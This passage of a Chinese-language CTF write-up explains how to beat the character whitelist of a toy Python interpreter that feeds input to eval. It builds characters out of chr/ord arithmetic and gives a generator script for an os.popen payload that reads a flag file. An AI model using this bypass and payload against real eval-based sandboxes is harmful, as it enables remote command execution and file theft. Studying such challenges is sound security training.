        commands = code.split(';')
        for command in commands:
            command = command.strip()
            if command:
                self.execute_command(command)

    def execute_command(self, command):
        if '=' in command:
            variable, expression = command.split('=', 1)
            variable = variable.strip()
            result = self.evaluate_expression(expression.strip())
            self.variables[variable] = result
        #执行打印操作
        elif command.startswith('cdhor(') and command.endswith(')'):
            expression = command[6:-1].strip()
            result = self.evaluate_expression(expression)
            print(result)
        else:
            print(f"未知指令: {command}")
            return("")
    def evaluate_expression(self, expression):
        for var, value in self.variables.items():
            expression = expression.replace(var, str(value))
        try:
            return eval(expression, {}, {})
        except Exception as e:
            print(f"执行出错: {e}")
            return None

    def checker(self, string):
        try:
            string.encode("ascii")
        except UnicodeEncodeError:
            return False
        allow_chr = '0cdhor+-*/=()"\'; '
        for char in string:
            if char not in allow_chr:
                return False

def executer(code):
    outputIO = StringIO()
    interpreter = StupidInterpreter()
    with redirect_stdout(outputIO):
        interpreter.interpret(code)
    output = outputIO.getvalue()
    return(output)

if __name__ == '__main__':
    app.run(debug=False)
```

首先通过白名单绕过

```java
allow_chr = '0cdhor+-*/=()"\'; '
```

这里最后会进行执行一个eval函数，而要做的就是将expression来进行拼接为一个能执行的字符串

```java
return eval(expression, {}, {})
```

首先可以用python的两个函数

```java
chr() //通过ascii码转字符
ord() //将字符转ascii码
```

这里就可以拼接出一个数字

```java
ord('*')-ord(')') //这个是数字 1
//通过+就可以拼凑出一个字符的ascii
```

比如通过python脚本来进行编写就可以得到一个字符得ascii码

```java
a='a'
# print(a)
qwe=""
for i in a:
    #print(ord(i))
    d=ord(i)
    s="ord('*')-ord(')')"
    f=1
    while(f<d):
        s+="+ord('*')-ord(')')"
        f+=1
    #print(s)
    qwe="chr("+s+")"
print(qwe)
//chr(ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')')+ord('*')-ord(')'))
print(eval(qwe)) //a
```

这里就可以开始分析如何拼接字符串和构造poc链了，这里主要是两个符号来进行执行

```java
if '=' in command:
    variable, expression = command.split('=', 1)
    variable = variable.strip()
    result = self.evaluate_expression(expression.strip())
    self.variables[variable] = result
#执行打印操作
elif command.startswith('cdhor(') and command.endswith(')'):
    expression = command[6:-1].strip()
    result = self.evaluate_expression(expression)
    print(result)
```

这里首先是可以通过;号来隔开每个不同的命令，而有两个命令执行形式不同，一个为=，另外一个为cdhor()

先去看看 = 号发生了什么，其实就是将等号右边的命令进行执行了，左边的作为新的键名，键值为执行结果，这里就可以大胆的想，这里就可以实现对字符串的拼接，如果将我们poc链需要的字典放到创建的集合中就可以开始拼接字符串

其实关键在执行命令时有一个替换的过程

```java
for var, value in self.variables.items():
    expression = expression.replace(var, str(value))
```

这里如果将字典构建完成后，我们在通过cdhor()来执行拼接的结果就可以绕过，并且执行命令，下面的python脚本就可以开始执行,但是脚本还需要自动进行拼接，还有可能比较长，但是不影响，只是怎么简单怎么来

```python
#首先实现字典的构造，这里构造的qwe前面会多一个;号，去掉即可
a='>:+asdfghjklqwertyuiopzxcvbnm_[\'"N]().{}, 0123456789/'
qwe=""
for i in a:
    #print(ord(i))
    d=ord(i)
    s="ord('*')-ord(')')"
    f=1
    while(f<d):
        s+="+ord('*')-ord(')')"
        f+=1
    #print(s)
    ss="chr("+s+")"
    dd=ss+"="+ss
    #print(ss)
    qwe=qwe+";"+dd
print(qwe)
print()
#下面构造执行命令的payload
b="globals()['__builtins__']['eval']('__import__(\"os\").popen(\"cat /fl44gggg\").read()')"
asd=""
for i in b:
    #print(ord(i))
    d=ord(i)
    s="ord('*')-ord(')')"
    f=1
    while(f<d):
        s+="+ord('*')-ord(')')"
        f+=1
    #print(s)
    ss="chr("+s+")"
    dd=ss+"="+ss
    #print(ss)
    asd=asd+ss
print("cdhor("+asd+")")
```

这里需要注意如果直接执行命令就只会输出0或者1,但是我们可以通过ssti的方法通过.read()来让print输出结果
